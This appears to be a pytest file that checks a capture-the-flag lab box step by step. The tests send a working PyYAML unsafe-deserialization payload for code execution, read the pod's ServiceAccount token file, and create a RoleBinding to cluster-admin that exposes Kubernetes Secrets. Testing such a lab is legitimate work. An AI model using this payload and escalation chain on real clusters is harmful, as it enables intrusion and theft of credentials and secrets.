"""Phase 25 verification: cloudbreak-god-clusterbreak -- the God
capstone of "Cloudbreak Pipeline", the hardest, most novel finale in
either new game. Headline technique: a real Kubernetes RBAC
privilege-escalation chain to cluster-admin, distinct in *kind* (not
just scope) from cloudbreak-expert-k8sedge's own k8s_secret_exposure
grant (see K8sRbacPrivescSpec's docstring in orchestrator/boxes/
registry.py).

Entry vector: a "cluster config preview" tool that parses pasted YAML
with PyYAML's full, non-safe `yaml.Loader` (not `SafeLoader`) -- a
real, well-known CVE-class misuse that happily constructs and calls
arbitrary importable Python callables via `!!python/object/apply:`
tags. That RCE steals the pod's own auto-mounted default
ServiceAccount token, which the real KubernetesBackend capability
(k8s_rbac_privesc) has deliberately over-granted: `create` on
rolebindings plus `bind` on clusterroles, with NO other rights at all
(no generic secrets access). That pair is a genuine, well-known k8s
RBAC escalation primitive -- the stolen token can create a RoleBinding
in its OWN namespace referencing the built-in `cluster-admin`
ClusterRole, which immediately grants that ClusterRole's full rule set
scoped to just that namespace. Everything past the initial RCE
happens entirely in-cluster (each step is itself another RCE call
hitting https://kubernetes.default.svc with the stolen token) -- the
exact way a real attacker pivots after landing RCE inside a pod, no
extra published port for the k8s API needed at all.

Kubernetes-only (BoxSpec.kubernetes_only, set whenever a spec declares
k8s_rbac_privesc) -- enforced at the API layer with a clean 400,
verified here.

10 real flags, climbing difficulty: recon (flags 1-3) -> a verbose
parser error revealing the real (non-safe) YAML loader in use (flag 4)
-> real RCE via a crafted python/object/apply payload (flag 5) ->
stealing the ServiceAccount token and reading the one Secret the
narrow Role intentionally exposes without any escalation (flag 6) ->
confirming the 4 "vault" Secrets are genuinely denied beforehand ->
the real self-escalating RoleBinding creation -> reading all 4 vault
Secrets only after that escalation succeeds (flags 7-10). A final
cross-namespace check confirms the escalation stays genuinely
namespace-scoped, not a real cluster-wide compromise -- the same
property confirmed empirically against a real cluster before this box
was built.

Real HTTP, a real PyYAML deserialization RCE, a real stolen
ServiceAccount token used to perform a real Kubernetes RBAC
self-escalation against the real API server -- no mocks. Requires the
box image already built (ctf-boxes/cloudbreak-god-clusterbreak:latest)
and a running orchestrator reachable at ORCHESTRATOR_TEST_URL with a
real Kubernetes backend configured.
"""
import base64
import hashlib
import hmac
import json
import os
import re
import secrets as pysecrets

import pytest
import requests

BASE_URL = os.environ.get("ORCHESTRATOR_TEST_URL", "http://127.0.0.1:9100")
BOX_ID = "cloudbreak-god-clusterbreak"
_TEAM_ID_BASE = pysecrets.randbelow(1_000_000)

K8S_API = "https://kubernetes.default.svc"
TOKEN_PATH = "/var/run/secrets/kubernetes.io/serviceaccount/token"
NS_PATH = "/var/run/secrets/kubernetes.io/serviceaccount/namespace"


def expected_flag(secret: str, n: int) -> str:
    digest = hmac.new(secret.encode(), f"{BOX_ID}:{n}".encode(), hashlib.sha256).hexdigest()
    return f"HLC{{{digest[:10]}}}"


def _port(inst: dict, container_port: int) -> int:
    for p in inst["ports"]:
        if p["container_port"] == container_port:
            return p["host_port"]
    raise AssertionError(f"no port {container_port} in instance ports: {inst['ports']}")


def _rce(base: str, argv: list[str], timeout: float = 15.0) -> dict:
    """Runs argv on the target via the box's own YAML-loader RCE
    primitive (the real PyYAML `yaml.Loader` honoring a
    `!!python/object/apply:subprocess.check_output` tag), returning the
    endpoint's parsed JSON response."""
    payload = "!!python/object/apply:subprocess.check_output\n" + json.dumps([argv])
    r = requests.post(f"{base}/api/preview", data=payload, timeout=timeout)
    return r.json()


def _rce_text(base: str, argv: list[str], timeout: float = 15.0) -> str:
    """Same as _rce, but unwraps the `repr(bytes)` the app's own
    `{"parsed": repr(parsed)}` response wraps a successful
    subprocess.check_output() call's output in -- exactly what a real
    player has to parse back out, not a convenience the box provides."""
    body = _rce(base, argv, timeout=timeout)
    assert "parsed" in body, f"RCE call failed or returned an error: {body}"
    m = re.match(r"^b'(.*)'$", body["parsed"], re.DOTALL)
    assert m, f"unexpected RCE response shape: {body['parsed']!r}"
    return m.group(1).encode().decode("unicode_escape")


@pytest.fixture
def box_instance():
    team_id = _TEAM_ID_BASE
    secret = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id, "box_id": BOX_ID, "team_secret": secret, "backend": "kubernetes"},
    )
    r.raise_for_status()
    inst = r.json()
    try:
        yield inst, secret
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")


def test_docker_backend_rejected():
    """This box only makes sense against a real Kubernetes RBAC model
    -- DockerBackend has no equivalent at all, so the API layer must
    reject it cleanly rather than attempting (and failing deep inside
    the backend) to provision it."""
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": _TEAM_ID_BASE + 9999, "box_id": BOX_ID, "team_secret": "irrelevant", "backend": "docker"},
    )
    assert r.status_code == 400
    assert "kubernetes" in r.json()["detail"].lower()


def test_full_ten_flag_chain(box_instance):
    inst, secret = box_instance
    host = inst["entry_host"]
    port = _port(inst, 5000)
    base = f"http://{host}:{port}"

    # Flags 1-3: plain recon.
    index = requests.get(f"{base}/", timeout=10).text
    assert expected_flag(secret, 1) in index
    docs = requests.get(f"{base}/docs", timeout=10).text
    assert expected_flag(secret, 2) in docs
    about = requests.get(f"{base}/about", timeout=10).text
    assert expected_flag(secret, 3) in about

    # Flag 4: a malformed YAML body's verbose error reveals the real
    # (non-safe) loader in use.
    error_resp = requests.post(f"{base}/api/preview", data="{bad: [yaml", timeout=10)
    assert error_resp.status_code == 400
    body = error_resp.json()
    assert expected_flag(secret, 4) in body["note"]
    assert "yaml.Loader" in body["note"]

    # Flag 5: real RCE via a crafted python/object/apply payload,
    # reading a local proof-of-concept file.
    rce_proof = _rce_text(base, ["cat", "/opt/app/data/rce-proof.txt"])
    assert expected_flag(secret, 5) in rce_proof

    # Steal the pod's own auto-mounted default ServiceAccount token.
    token = _rce_text(base, ["cat", TOKEN_PATH]).strip()
    ns = _rce_text(base, ["cat", NS_PATH]).strip()
    assert token and ns

    # Flag 6: the one Secret the narrow Role grants directly, no
    # escalation needed -- confirms the stolen token authenticates
    # against the real in-cluster API server at all.
    recon = _rce(base, [
        "curl", "-sk", "-H", f"Authorization: Bearer {token}",
        f"{K8S_API}/api/v1/namespaces/{ns}/secrets/nimbus-ops-canary",
    ])
    recon_json = json.loads(re.match(r"^b'(.*)'$", recon["parsed"], re.DOTALL).group(1).encode().decode("unicode_escape"))
    recon_value = base64.b64decode(recon_json["data"]["value"]).decode()
    assert recon_value == expected_flag(secret, 6)

    # Confirm the 4 vault Secrets are genuinely denied before escalating.
    denied = _rce(base, [
        "curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}",
        "-H", f"Authorization: Bearer {token}",
        f"{K8S_API}/api/v1/namespaces/{ns}/secrets/nimbus-god-vault-1",
    ])
    denied_code = re.match(r"^b'(.*)'$", denied["parsed"], re.DOTALL).group(1)
    assert denied_code == "403"

    # The real escalation: create a RoleBinding in this SAME namespace
    # referencing the built-in cluster-admin ClusterRole, using the
    # narrow Role's own over-grant (create rolebindings + bind
    # clusterroles). No new token needed -- RBAC changes apply
    # immediately to the existing token.
    rb_json = json.dumps({
        "apiVersion": "rbac.authorization.k8s.io/v1",
        "kind": "RoleBinding",
        "metadata": {"name": "nimbus-selfpwn"},
        "subjects": [{"kind": "ServiceAccount", "name": "default", "namespace": ns}],
        "roleRef": {"apiGroup": "rbac.authorization.k8s.io", "kind": "ClusterRole", "name": "cluster-admin"},
    })
    escalate = _rce(base, [
        "curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}", "-X", "POST",
        "-H", f"Authorization: Bearer {token}", "-H", "Content-Type: application/json",
        f"{K8S_API}/apis/rbac.authorization.k8s.io/v1/namespaces/{ns}/rolebindings",
        "-d", rb_json,
    ])
    escalate_code = re.match(r"^b'(.*)'$", escalate["parsed"], re.DOTALL).group(1)
    assert escalate_code == "201", f"RoleBinding creation did not succeed: {escalate_code}"

    # Flags 7-10: the 4 vault Secrets, readable now only because of
    # the self-escalation that just happened.
    expected_vault = [expected_flag(secret, n) for n in (7, 8, 9, 10)]
    found_vault = []
    for i in range(1, 5):
        resp = _rce(base, [
            "curl", "-sk", "-H", f"Authorization: Bearer {token}",
            f"{K8S_API}/api/v1/namespaces/{ns}/secrets/nimbus-god-vault-{i}",
        ])
        vault_json = json.loads(re.match(r"^b'(.*)'$", resp["parsed"], re.DOTALL).group(1).encode().decode("unicode_escape"))
        found_vault.append(base64.b64decode(vault_json["data"]["value"]).decode())
    assert sorted(found_vault) == sorted(expected_vault)

    # The escalation stays genuinely namespace-scoped -- cluster-admin
    # here does NOT mean a real cluster-wide compromise. Confirmed
    # empirically against a real cluster before this box was built;
    # re-asserted here as a permanent regression check.
    cross_ns = _rce(base, [
        "curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}",
        "-H", f"Authorization: Bearer {token}",
        f"{K8S_API}/api/v1/namespaces/kube-system/secrets",
    ])
    cross_ns_code = re.match(r"^b'(.*)'$", cross_ns["parsed"], re.DOTALL).group(1)
    assert cross_ns_code == "403"


def test_idempotent_create(box_instance):
    inst, secret = box_instance
    r = requests.post(
        f"{BASE_URL}/instances",
        json={
            "team_id": inst["team_id"], "box_id": BOX_ID, "team_secret": "a-different-secret-must-be-ignored",
            "backend": "kubernetes",
        },
    )
    r.raise_for_status()
    assert r.json()["instance_id"] == inst["instance_id"]


def test_cross_team_flag_isolation(box_instance):
    inst, secret = box_instance
    team_id_b = inst["team_id"] + 1000
    secret_b = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id_b, "box_id": BOX_ID, "team_secret": secret_b, "backend": "kubernetes"},
    )
    r.raise_for_status()
    inst_b = r.json()
    try:
        host_a, port_a = inst["entry_host"], _port(inst, 5000)
        host_b, port_b = inst_b["entry_host"], _port(inst_b, 5000)
        index_a = requests.get(f"http://{host_a}:{port_a}/", timeout=10).text
        index_b = requests.get(f"http://{host_b}:{port_b}/", timeout=10).text
        assert expected_flag(secret, 1) in index_a
        assert expected_flag(secret_b, 1) in index_b
        assert expected_flag(secret, 1) != expected_flag(secret_b, 1)
        assert expected_flag(secret, 1) not in index_b
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst_b['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")
